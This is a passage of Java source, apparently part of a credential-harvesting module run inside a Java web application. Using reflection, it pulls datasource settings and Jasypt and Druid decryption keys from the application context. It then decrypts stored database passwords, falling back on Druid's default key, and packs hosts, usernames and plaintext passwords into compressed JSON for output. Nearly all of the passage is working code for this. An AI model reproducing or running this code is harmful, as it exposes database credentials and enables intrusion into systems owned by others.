        m.put("url", "");
        m.put("connection_string", "");
        m.put("driver_class", "");
        m.put("driver_libs", new ArrayList());
        m.put("pool_type", "");
        m.put("properties", new LinkedHashMap());
        return m;
    }

    private static Object invokeNoArg(Object target, String methodName) {
        if (target == null) return null;
        try {
            Method m = target.getClass().getMethod(methodName, new Class[0]);
            m.setAccessible(true);
            return m.invoke(target, new Object[0]);
        } catch (Throwable ignored) {
            return null;
        }
    }

    private static Object invokeOneStr(Object target, String methodName, String arg) {
        if (target == null) return null;
        try {
            Method m = target.getClass().getMethod(methodName, new Class[]{String.class});
            m.setAccessible(true);
            return m.invoke(target, new Object[]{arg});
        } catch (Throwable ignored) {
            return null;
        }
    }

    private static String firstGetterStr(Object target, String[] methods) {
        for (int i = 0; i < methods.length; i++) {
            Object v = invokeNoArg(target, methods[i]);
            if (v != null) {
                String s = String.valueOf(v).trim();
                if (s.length() > 0) return s;
            }
        }
        return "";
    }

    private static Object readFieldValue(Object target, String fieldName) {
        Class cls = target.getClass();
        while (cls != null && cls != Object.class) {
            try {
                Field f = cls.getDeclaredField(fieldName);
                f.setAccessible(true);
                return f.get(target);
            } catch (Throwable ignored) {
                cls = cls.getSuperclass();
            }
        }
        return null;
    }

    private static String firstFieldStr(Object target, String[] fields) {
        for (int i = 0; i < fields.length; i++) {
            Object v = readFieldValue(target, fields[i]);
            if (v instanceof String) {
                String s = ((String) v).trim();
                if (s.length() > 0) return s;
            }
        }
        return "";
    }

    private static String resolveClassJarPath(String className, ClassLoader cl) {
        if (className == null || className.length() == 0 || cl == null) return "";
        try {
            URL u = cl.getResource(className.replace('.', '/') + ".class");
            return extractJarOrClassRoot(u, className);
        } catch (Throwable ignored) {
            return "";
        }
    }

    private static String extractJarOrClassRoot(URL u, String className) {
        String p = extractPathFromUrl(u);
        if (p.length() == 0) return "";
        String low = p.toLowerCase(Locale.ENGLISH);
        if (low.endsWith(".jar")) {
            return p;
        }
        if (low.endsWith(".class") && className != null && className.length() > 0) {
            String norm = p.replace('\\', '/');
            String rel = "/" + className.replace('.', '/') + ".class";
            if (norm.length() > rel.length() && norm.endsWith(rel)) {
                String root = norm.substring(0, norm.length() - rel.length());
                if (File.separatorChar == '\\') {
                    root = root.replace('/', '\\');
                }
                File rf = new File(root);
                if (rf.isDirectory()) {
                    return canonicalPath(rf);
                }
            }
            return "";
        }
        File f = new File(p);
        return f.isDirectory() ? p : "";
    }

    private static String extractJarOrRootFromServiceUrl(URL u) {
        String p = extractPathFromUrl(u);
        if (p.length() == 0) return "";
        String low = p.toLowerCase(Locale.ENGLISH);
        if (low.endsWith(".jar")) {
            return p;
        }
        String norm = p.replace('\\', '/');
        String rel = "/META-INF/services/java.sql.Driver";
        if (norm.length() > rel.length() && norm.endsWith(rel)) {
            String root = norm.substring(0, norm.length() - rel.length());
            if (File.separatorChar == '\\') {
                root = root.replace('/', '\\');
            }
            File rf = new File(root);
            if (rf.isDirectory()) {
                return canonicalPath(rf);
            }
        }
        return "";
    }

    private static String extractPathFromUrl(URL u) {
        if (u == null) return "";
        String raw = u.toExternalForm();
        if (raw == null || raw.length() == 0) return "";
        String p = raw;
        if (p.startsWith("jar:")) {
            p = p.substring(4);
            int bang = p.indexOf("!/");
            if (bang > 0) p = p.substring(0, bang);
        } else if (p.startsWith("war:")) {
            p = p.substring(4);
            int sep = p.indexOf("*/");
            if (sep > 0) p = p.substring(0, sep);
        }
        if (p.startsWith("file:")) {
            try {
                return canonicalPath(new File(new URI(p)));
            } catch (Throwable ignored) {
                String sub = p.substring(5);
                if (sub.startsWith("//")) sub = sub.substring(2);
                return urlDecodeSafe(sub);
            }
        }
        return "";
    }

    private static String readStreamBounded(InputStream in, long maxBytes) {
        if (in == null) return "";
        try {
            ByteArrayOutputStream baos = new ByteArrayOutputStream(4096);
            byte[] buf = new byte[4096];
            long total = 0;
            int n;
            while ((n = in.read(buf)) > 0) {
                if (total + n > maxBytes) {
                    baos.write(buf, 0, (int) (maxBytes - total));
                    break;
                }
                baos.write(buf, 0, n);
                total += n;
            }
            return new String(baos.toByteArray(), "UTF-8");
        } catch (Throwable ignored) {
            return "";
        } finally {
            quietCloseStream(in);
        }
    }

    private static List normalizeRoots(List rawRoots) {
        List out = new ArrayList();
        for (int i = 0; i < rawRoots.size(); i++) {
            String r = ((String) rawRoots.get(i)).trim();
            if (r.length() == 0) continue;
            File f = new File(r);
            String cp = canonicalPath(f);
            if (!out.contains(cp)) {
                out.add(cp);
            }
        }
        return out;
    }

    private static boolean isPathUnderRoots(String candidatePath, List roots) {
        if (roots == null || roots.isEmpty()) return true;
        if (candidatePath == null || candidatePath.trim().length() == 0) return false;
        String normCand = canonicalPath(new File(candidatePath));
        boolean win = File.separatorChar == '\\';
        String cmpCand = win ? normCand.toLowerCase(Locale.ENGLISH) : normCand;
        for (int i = 0; i < roots.size(); i++) {
            String r = (String) roots.get(i);
            String cmpRoot = win ? r.toLowerCase(Locale.ENGLISH) : r;
            if (cmpCand.equals(cmpRoot)) return true;
            String prefix = cmpRoot.endsWith(File.separator) ? cmpRoot : (cmpRoot + File.separator);
            if (cmpCand.startsWith(prefix)) return true;
        }
        return false;
    }

    private static void addUniqueLoader(List loaders, ClassLoader cl) {
        if (cl == null || loaders.size() >= 32) return;
        for (int i = 0; i < loaders.size(); i++) {
            if (loaders.get(i) == cl) return;
        }
        loaders.add(cl);
    }

    private static void addUniqueObj(List list, Object obj) {
        if (obj == null) return;
        for (int i = 0; i < list.size(); i++) {
            if (list.get(i) == obj) return;
        }
        list.add(obj);
    }

    private static void addUniqueDir(List dirs, File f) {
        if (f == null || !f.isDirectory()) return;
        String cp = canonicalPath(f);
        for (int i = 0; i < dirs.size(); i++) {
            if (cp.equals(canonicalPath((File) dirs.get(i)))) return;
        }
        dirs.add(f);
    }

    private static List singletonList(String item) {
        List l = new ArrayList(1);
        l.add(item);
        return l;
    }

    private static String canonicalPath(File f) {
        try {
            return f.getCanonicalPath();
        } catch (Throwable ignored) {
            return f.getAbsolutePath();
        }
    }

    private static String urlDecodeSafe(String s) {
        try {
            return URLDecoder.decode(s, "UTF-8");
        } catch (Throwable ignored) {
            return s;
        }
    }

    private static int parsePort(String s) {
        if (s == null) return 0;
        s = s.trim();
        if (s.length() == 0) return 0;
        try {
            int p = Integer.parseInt(s);
            return (p > 0 && p <= 65535) ? p : 0;
        } catch (Throwable ignored) {
            return 0;
        }
    }

    private static String firstMapStr(Map m, String[] keys) {
        for (int i = 0; i < keys.length; i++) {
            Object v = m.get(keys[i]);
            if (v != null) {
                String s = String.valueOf(v).trim();
                if (s.length() > 0) return s;
            }
        }
        return "";
    }

    private static String firstMapStrIgnoreCase(Map m, String[] keys) {
        for (int i = 0; i < keys.length; i++) {
            String target = keys[i];
            for (Iterator it = m.entrySet().iterator(); it.hasNext();) {
                Map.Entry e = (Map.Entry) it.next();
                if (target.equalsIgnoreCase(String.valueOf(e.getKey()))) {
                    String s = strVal(e.getValue()).trim();
                    if (s.length() > 0) return s;
                }
            }
        }
        return "";
    }

    private static String strVal(Object v) {
        return v == null ? "" : String.valueOf(v);
    }

    private static int intVal(Object v) {
        if (v instanceof Number) return ((Number) v).intValue();
        return parsePort(strVal(v));
    }

    // ==================== Jasypt & Druid Decryption ====================

    private static void initDecryptContext(Map decryptCtx, List loaders) {
        decryptCtx.put("loaders", loaders);
        decryptCtx.put("string_encryptors", new ArrayList());
        decryptCtx.put("property_resolvers", new ArrayList());
        decryptCtx.put("jasypt_passwords", new ArrayList());
        decryptCtx.put("jasypt_props", new LinkedHashMap());
        decryptCtx.put("druid_public_keys", new ArrayList());
        decryptCtx.put("seen_objs", new IdentityHashMap());
    }

    private static void collectContextDecryptors(Object ctx, Map decryptCtx) {
        if (ctx == null) return;
        ClassLoader cl = ctx.getClass().getClassLoader();
        List loaders = (List) decryptCtx.get("loaders");
        addUniqueLoader(loaders, cl);
        IdentityHashMap seenObjs = (IdentityHashMap) decryptCtx.get("seen_objs");
        List encryptors = (List) decryptCtx.get("string_encryptors");
        List resolvers = (List) decryptCtx.get("property_resolvers");

        String[] encClsNames = new String[]{"org.jasypt.encryption.StringEncryptor"};
        for (int i = 0; i < encClsNames.length; i++) {
            try {
                Class encCls = Class.forName(encClsNames[i], false, cl);
                Map beans = getBeansOfTypeSafe(ctx, encCls);
                if (beans != null) {
                    for (Iterator it = beans.values().iterator(); it.hasNext();) {
                        Object b = it.next();
                        if (b != null && !seenObjs.containsKey(b)) {
                            seenObjs.put(b, Boolean.TRUE);
                            encryptors.add(b);
                        }
                    }
                }
            } catch (Throwable ignored) {}
        }

        String[] resClsNames = new String[]{"com.ulisesbocchio.jasyptspringboot.EncryptablePropertyResolver"};
        for (int i = 0; i < resClsNames.length; i++) {
            try {
                Class resCls = Class.forName(resClsNames[i], false, cl);
                Map beans = getBeansOfTypeSafe(ctx, resCls);
                if (beans != null) {
                    for (Iterator it = beans.values().iterator(); it.hasNext();) {
                        Object b = it.next();
                        if (b != null && !seenObjs.containsKey(b)) {
                            seenObjs.put(b, Boolean.TRUE);
                            resolvers.add(b);
                        }
                    }
                }
            } catch (Throwable ignored) {}
        }
    }

    private static void harvestJasyptAndDruidPropsFromEnv(Object env, Map decryptCtx) {
        if (env == null) return;
        String[] keys = new String[]{
            "jasypt.encryptor.password",
            "jasypt.encryptor.algorithm",
            "jasypt.encryptor.iv-generator-classname",
            "jasypt.encryptor.salt-generator-classname",
            "jasypt.encryptor.key-obtention-iterations",
            "config.decrypt.key",
            "spring.datasource.druid.public-key",
            "spring.datasource.druid.connection-properties"
        };
        for (int i = 0; i < keys.length; i++) {
            try {
                Object v = invokeOneStr(env, "getProperty", keys[i]);
                if (v != null) {
                    harvestDecryptPropPair(keys[i], String.valueOf(v), decryptCtx);
                }
            } catch (Throwable ignored) {}
        }
    }

    private static void harvestDecryptPropPair(String rawKey, String val, Map decryptCtx) {
        if (rawKey == null || val == null || decryptCtx == null) return;
        String v = val.trim();
        if (v.length() == 0) return;
        String low = rawKey.toLowerCase(Locale.ENGLISH).trim();
        String norm = low.replace('_', '.').replace('-', '.');

        if ("jasypt.encryptor.password".equals(norm) || "jasypt.encryptor.password".equals(low)) {
            List pws = (List) decryptCtx.get("jasypt_passwords");
            if (!pws.contains(v)) pws.add(v);
        } else if (norm.startsWith("jasypt.encryptor.")) {
            Map jp = (Map) decryptCtx.get("jasypt_props");
            jp.put(norm, v);
        } else if ("config.decrypt.key".equals(norm) || norm.endsWith(".public.key") || "publickey".equals(norm) || norm.endsWith(".publickey")) {
            List pks = (List) decryptCtx.get("druid_public_keys");
            if (!pks.contains(v)) pks.add(v);
        } else if (norm.endsWith(".connection.properties") || "connectionproperties".equals(norm) || "connection.properties".equals(norm)) {
            Map tmp = new LinkedHashMap();
            parseSemicolonPropsInto(v, tmp);
            Object k = tmp.get("config.decrypt.key");
            if (k != null && strVal(k).trim().length() > 0) {
                List pks = (List) decryptCtx.get("druid_public_keys");
                String ks = strVal(k).trim();
                if (!pks.contains(ks)) pks.add(ks);
            }
        }
    }

    private static void parseSemicolonPropsInto(String raw, Map dst) {
        if (raw == null || raw.length() == 0 || dst == null) return;
        String[] parts = raw.split(";");
        for (int i = 0; i < parts.length; i++) {
            String part = parts[i].trim();
            if (part.length() == 0) continue;
            int eq = part.indexOf('=');
            if (eq > 0) {
                String k = part.substring(0, eq).trim();
                String v = part.substring(eq + 1).trim();
                if (k.length() > 0 && v.length() > 0) {
                    dst.put(k, v);
                }
            }
        }
    }

    private static boolean isJasyptWrapped(String val) {
        if (val == null) return false;
        String t = val.trim();
        return t.startsWith("ENC(") && t.endsWith(")") && t.length() > 5;
    }

    private static void decryptCandidates(List candidates, Map decryptCtx) {
        if (candidates == null || candidates.isEmpty()) return;
        for (int i = 0; i < candidates.size(); i++) {
            Map cand = (Map) candidates.get(i);
            String pass = strVal(cand.get("password")).trim();
            if (pass.length() == 0) continue;

            if (isJasyptWrapped(pass)) {
                String plain = tryDecryptJasypt(pass, decryptCtx);
                if (plain != null && plain.length() > 0 && !isJasyptWrapped(plain)) {
                    cand.put("password", plain);
                    cand.put("decrypted_via", "jasypt");
                    cand.put("raw_encrypted_value", pass);
                    continue;
                }
            }

            if (shouldAttemptDruidDecrypt(cand, pass, decryptCtx)) {
                String plain = tryDecryptDruid(cand, pass, decryptCtx);
                if (plain != null && plain.length() > 0 && !plain.equals(pass)) {
                    cand.put("password", plain);
                    cand.put("decrypted_via", "druid_config_tools");
                    cand.put("raw_encrypted_value", pass);
                }
            }
        }
    }

    private static String tryDecryptJasypt(String rawVal, Map decryptCtx) {
        String inner = rawVal.substring(4, rawVal.length() - 1);
        List resolvers = (List) decryptCtx.get("property_resolvers");
        for (int i = 0; i < resolvers.size(); i++) {
            Object r = resolvers.get(i);
            try {
                Method m = r.getClass().getMethod("resolvePropertyValue", new Class[]{String.class});
                m.setAccessible(true);
                Object res = m.invoke(r, new Object[]{rawVal});
                if (res instanceof String && ((String) res).length() > 0 && !isJasyptWrapped((String) res)) {
                    return (String) res;
                }
            } catch (Throwable ignored) {}
        }

        List encryptors = (List) decryptCtx.get("string_encryptors");
        for (int i = 0; i < encryptors.size(); i++) {
            Object enc = encryptors.get(i);
            try {
                Method m = enc.getClass().getMethod("decrypt", new Class[]{String.class});
                m.setAccessible(true);
                Object res = m.invoke(enc, new Object[]{inner});
                if (res instanceof String && ((String) res).length() > 0) {
                    return (String) res;
                }
            } catch (Throwable ignored) {}
        }

        List pws = (List) decryptCtx.get("jasypt_passwords");
        if (!pws.isEmpty()) {
            List loaders = (List) decryptCtx.get("loaders");
            Map jp = (Map) decryptCtx.get("jasypt_props");
            for (int pi = 0; pi < pws.size(); pi++) {
                String secret = (String) pws.get(pi);
                for (int li = 0; li < loaders.size(); li++) {
                    ClassLoader cl = (ClassLoader) loaders.get(li);
                    if (cl == null) continue;
                    try {
                        Class pbeCls = Class.forName("org.jasypt.encryption.pbe.StandardPBEStringEncryptor", false, cl);
                        Object enc = pbeCls.newInstance();
                        invokeOneStr(enc, "setPassword", secret);
                        String alg = strVal(jp.get("jasypt.encryptor.algorithm"));
                        if (alg.length() > 0) invokeOneStr(enc, "setAlgorithm", alg);
                        String ivClsName = strVal(jp.get("jasypt.encryptor.iv.generator.classname"));
                        if (ivClsName.length() > 0) {
                            try {
                                Class ivCls = Class.forName(ivClsName, false, cl);
                                Method setIv = pbeCls.getMethod("setIvGenerator", new Class[]{Class.forName("org.jasypt.iv.IvGenerator", false, cl)});
                                setIv.invoke(enc, new Object[]{ivCls.newInstance()});
                            } catch (Throwable ignored) {}
                        }
                        Method decM = pbeCls.getMethod("decrypt", new Class[]{String.class});
                        Object res = decM.invoke(enc, new Object[]{inner});
                        if (res instanceof String && ((String) res).length() > 0) {
                            return (String) res;
                        }
                    } catch (Throwable ignored) {}
                }
            }
        }
        return null;
    }

    private static boolean shouldAttemptDruidDecrypt(Map cand, String pass, Map decryptCtx) {
        String poolType = strVal(cand.get("pool_type")).toLowerCase(Locale.ENGLISH);
        String detail = strVal(cand.get("source_detail")).toLowerCase(Locale.ENGLISH);
        Map props = (Map) cand.get("properties");
        boolean hasDecryptFlag = props != null && (
            "true".equalsIgnoreCase(strVal(props.get("config.decrypt")))
            || strVal(props.get("config.decrypt.key")).length() > 0
            || strVal(props.get("publicKey")).length() > 0
        );
        if (hasDecryptFlag || "druid".equals(poolType) || detail.indexOf("druid") >= 0) {
            return true;
        }
        List globalKeys = (List) decryptCtx.get("druid_public_keys");
        if (globalKeys != null && !globalKeys.isEmpty() && looksLikeBase64Cipher(pass)) {
            return true;
        }
        return pass.length() >= 44 && looksLikeBase64Cipher(pass);
    }

    private static boolean looksLikeBase64Cipher(String s) {
        if (s == null || s.length() < 24) return false;
        for (int i = 0; i < s.length(); i++) {
            char c = s.charAt(i);
            if (!((c >= 'A' && c <= 'Z') || (c >= 'a' && c <= 'z') || (c >= '0' && c <= '9') || c == '+' || c == '/' || c == '=')) {
                return false;
            }
        }
        return true;
    }

    private static String tryDecryptDruid(Map cand, String cipher, Map decryptCtx) {
        List pubKeys = new ArrayList();
        Map props = (Map) cand.get("properties");
        if (props != null) {
            String k1 = strVal(props.get("config.decrypt.key")).trim();
            if (k1.length() > 0) pubKeys.add(k1);
            String k2 = strVal(props.get("publicKey")).trim();
            if (k2.length() > 0 && !pubKeys.contains(k2)) pubKeys.add(k2);
        }
        List globalKeys = (List) decryptCtx.get("druid_public_keys");
        if (globalKeys != null) {
            for (int i = 0; i < globalKeys.size(); i++) {
                String gk = strVal(globalKeys.get(i)).trim();
                if (gk.length() > 0 && !pubKeys.contains(gk)) pubKeys.add(gk);
            }
        }

        List loaders = (List) decryptCtx.get("loaders");
        for (int li = 0; li < loaders.size(); li++) {
            ClassLoader cl = (ClassLoader) loaders.get(li);
            if (cl == null) continue;
            Class cfgToolsCls = null;
            try {
                cfgToolsCls = Class.forName("com.alibaba.druid.filter.config.ConfigTools", false, cl);
            } catch (Throwable ignored) {}
            if (cfgToolsCls == null) continue;

            // 1. Two-arg ConfigTools.decrypt(publicKey, cipher)
            if (!pubKeys.isEmpty()) {
                try {
                    Method dec2 = cfgToolsCls.getMethod("decrypt", new Class[]{String.class, String.class});
                    for (int ki = 0; ki < pubKeys.size(); ki++) {
                        try {
                            Object res = dec2.invoke(null, new Object[]{pubKeys.get(ki), cipher});
                            if (res instanceof String && ((String) res).length() > 0) {
                                return (String) res;
                            }
                        } catch (Throwable ignored) {}
                    }
                } catch (Throwable ignored) {}
            }

            // 2. One-arg ConfigTools.decrypt(cipher) using Druid's built-in default public key
            try {
                Method dec1 = cfgToolsCls.getMethod("decrypt", new Class[]{String.class});
                Object res = dec1.invoke(null, new Object[]{cipher});
                if (res instanceof String && ((String) res).length() > 0) {
                    return (String) res;
                }
            } catch (Throwable ignored) {}
        }
        return null;
    }

    // ==================== JSON Encoding & NNEP Output ====================

    private static void appendCandidateJson(StringBuilder sb, Map c) {
        sb.append("{\"source_type\":");
        appendJsonStr(sb, strVal(c.get("source_type")));
        sb.append(",\"source_detail\":");
        appendJsonStr(sb, strVal(c.get("source_detail")));
        sb.append(",\"confidence\":");
        appendJsonStr(sb, strVal(c.get("confidence")));
        sb.append(",\"engine\":");
        appendJsonStr(sb, strVal(c.get("engine")));
        sb.append(",\"name_hint\":");
        appendJsonStr(sb, strVal(c.get("name_hint")));
        sb.append(",\"host\":");
        appendJsonStr(sb, strVal(c.get("host")));
        sb.append(",\"port\":").append(intVal(c.get("port")));
        sb.append(",\"database\":");
        appendJsonStr(sb, strVal(c.get("database")));
        sb.append(",\"schema\":");
        appendJsonStr(sb, strVal(c.get("schema")));
        sb.append(",\"path\":");
        appendJsonStr(sb, strVal(c.get("path")));
        sb.append(",\"username\":");
        appendJsonStr(sb, strVal(c.get("username")));
        sb.append(",\"password\":");
        appendJsonStr(sb, strVal(c.get("password")));
        sb.append(",\"url\":");
        appendJsonStr(sb, strVal(c.get("url")));
        sb.append(",\"connection_string\":");
        appendJsonStr(sb, strVal(c.get("connection_string")));
        sb.append(",\"driver_class\":");
        appendJsonStr(sb, strVal(c.get("driver_class")));
        sb.append(",\"driver_libs\":");
        appendJsonStringList(sb, (List) c.get("driver_libs"));
        sb.append(",\"pool_type\":");
        appendJsonStr(sb, strVal(c.get("pool_type")));
        if (Boolean.TRUE.equals(c.get("borrowable"))) {
            sb.append(",\"borrowable\":true");
        }
        if (c.get("pool_locator") instanceof Map) {
            sb.append(",\"pool_locator\":");
            appendStringMapJson(sb, (Map) c.get("pool_locator"));
        }
        String decVia = strVal(c.get("decrypted_via"));
        if (decVia.length() > 0) {
            sb.append(",\"decrypted_via\":");
            appendJsonStr(sb, decVia);
        }
        String rawEnc = strVal(c.get("raw_encrypted_value"));
        if (rawEnc.length() > 0) {
            sb.append(",\"raw_encrypted_value\":");
            appendJsonStr(sb, rawEnc);
        }
        sb.append(",\"properties\":");
        appendStringMapJson(sb, (Map) c.get("properties"));
        sb.append('}');
    }

    private static void appendDriverJson(StringBuilder sb, Map d) {
        sb.append("{\"driver_class\":");
        appendJsonStr(sb, strVal(d.get("driver_class")));
        sb.append(",\"jar_path\":");
        appendJsonStr(sb, strVal(d.get("jar_path")));
        sb.append(",\"engine_hint\":");
        appendJsonStr(sb, strVal(d.get("engine_hint")));
        sb.append(",\"backend\":");
        appendJsonStr(sb, strVal(d.get("backend")));
        sb.append('}');
    }

    private static void appendJsonStringList(StringBuilder sb, List list) {
        sb.append('[');
        if (list != null) {
            for (int i = 0; i < list.size(); i++) {
                if (i > 0) sb.append(',');
                appendJsonStr(sb, strVal(list.get(i)));
            }
        }
        sb.append(']');
    }

    private static void appendStringMapJson(StringBuilder sb, Map map) {
        sb.append('{');
        if (map != null) {
            int idx = 0;
            for (Iterator it = map.entrySet().iterator(); it.hasNext();) {
                Map.Entry e = (Map.Entry) it.next();
                if (idx++ > 0) sb.append(',');
                appendJsonStr(sb, strVal(e.getKey()));
                sb.append(':');
                appendJsonStr(sb, strVal(e.getValue()));
            }
        }
        sb.append('}');
    }

    private static void appendJsonStr(StringBuilder sb, String s) {
        sb.append('"');
        if (s != null) {
            for (int i = 0; i < s.length(); i++) {
                char c = s.charAt(i);
                if (c == '"') sb.append("\\\"");
                else if (c == '\\') sb.append("\\\\");
                else if (c == '\b') sb.append("\\b");
                else if (c == '\f') sb.append("\\f");
                else if (c == '\n') sb.append("\\n");
                else if (c == '\r') sb.append("\\r");
                else if (c == '\t') sb.append("\\t");
                else if (c < 0x20) {
                    String hex = Integer.toHexString(c);
                    sb.append("\\u");
                    for (int h = hex.length(); h < 4; h++) sb.append('0');
                    sb.append(hex);
                } else {
                    sb.append(c);
                }
            }
        }
        sb.append('"');
    }

    private static void emitSuccess(Map out, boolean nativeTypes, String json) {
        byte[] utf8;
        try {
            utf8 = json.getBytes("UTF-8");
        } catch (Throwable ignored) {
            utf8 = json.getBytes();
        }
        int origSize = utf8.length;
        byte[] wire = utf8;
        String z = "";
        if (utf8.length > 512) {
            byte[] gz = gzipBytes(utf8);
            if (gz != null && gz.length < utf8.length) {
                wire = gz;
                z = "g";
            }
        }
        if (nativeTypes) {
            out.put("ok", Boolean.TRUE);
        } else {
            putStr(out, false, "ok", "1");
        }
        out.put("rj", wire);
        if (z.length() > 0) {
            putStr(out, nativeTypes, "z", z);
        }
        putStr(out, nativeTypes, "sz", String.valueOf(origSize));
    }

    private static void emitError(Map out, boolean nativeTypes, String code, String message) {
        if (nativeTypes) {
            out.put("ok", Boolean.FALSE);
        } else {
            putStr(out, false, "ok", "0");
        }
        putStr(out, nativeTypes, "error_code", code != null && code.length() > 0 ? code : "inspect_failed");
        putStr(out, nativeTypes, "error_message", message != null && message.length() > 0 ? message : code);
    }

    private static byte[] gzipBytes(byte[] src) {
        try {
            ByteArrayOutputStream baos = new ByteArrayOutputStream(src.length / 2);
            GZIPOutputStream gz = new GZIPOutputStream(baos);
            gz.write(src);
            gz.close();
            return baos.toByteArray();
        } catch (Throwable ignored) {
            return null;
        }
    }

    private static void putStr(Map out, boolean nativeTypes, String key, String val) {
        if (nativeTypes) {
            out.put(key, val);
            return;
        }
        try {
            out.put(key, val.getBytes("UTF-8"));
        } catch (Throwable ignored) {
            out.put(key, val.getBytes());
        }
    }

    private static String valToStr(Object v) {
        if (v == null) return "";
        if (v instanceof byte[]) {
            try {
                return new String((byte[]) v, "UTF-8");
            } catch (Throwable ignored) {
                return new String((byte[]) v);
            }
        }
        return String.valueOf(v);
    }

    private static String argStr(Map args, String key, String def) {
        if (args == null) return def;
        Object v = args.get(key);
        if (v == null) return def;
        String s = valToStr(v);
        return s.length() > 0 ? s : def;
    }

    private static int argInt(Map args, String key, int def) {
        if (args == null) return def;
        Object v = args.get(key);
        if (v instanceof Number) return ((Number) v).intValue();
        String s = argStr(args, key, "").trim();
        if (s.length() == 0) return def;
        try {
            return Integer.parseInt(s);
        } catch (Throwable ignored) {
            return def;
        }
    }

    private static List argRoots(Map args) {
        List out = new ArrayList();
        if (args == null) return out;
        Object v = args.get("roots");
        if (v instanceof List) {
            List raw = (List) v;
            for (int i = 0; i < raw.size(); i++) {
                String s = valToStr(raw.get(i)).trim();
                if (s.length() > 0) out.add(s);
            }
        } else if (v instanceof String || v instanceof byte[]) {
            String raw = valToStr(v);
            String[] lines = raw.split("\\r?\\n");
            for (int i = 0; i < lines.length; i++) {
                String s = lines[i].trim();
                if (s.length() > 0) out.add(s);
            }
        }
        return out;
    }

    private static int clamp(int v, int lo, int hi) {
        return v < lo ? lo : (v > hi ? hi : v);
    }

    private static String formatThrowable(Throwable t) {
        if (t == null) return "unknown error";
        String msg = t.getMessage();
        return (msg != null && msg.length() > 0) ? (t.getClass().getSimpleName() + ": " + msg) : t.getClass().getName();
    }

    private static void quietCloseStream(InputStream s) {
        if (s != null) {
            try { s.close(); } catch (Throwable ignored) {}
        }
    }

    private static void quietCloseReader(Reader r) {
        if (r != null) {
            try { r.close(); } catch (Throwable ignored) {}
        }
    }
}
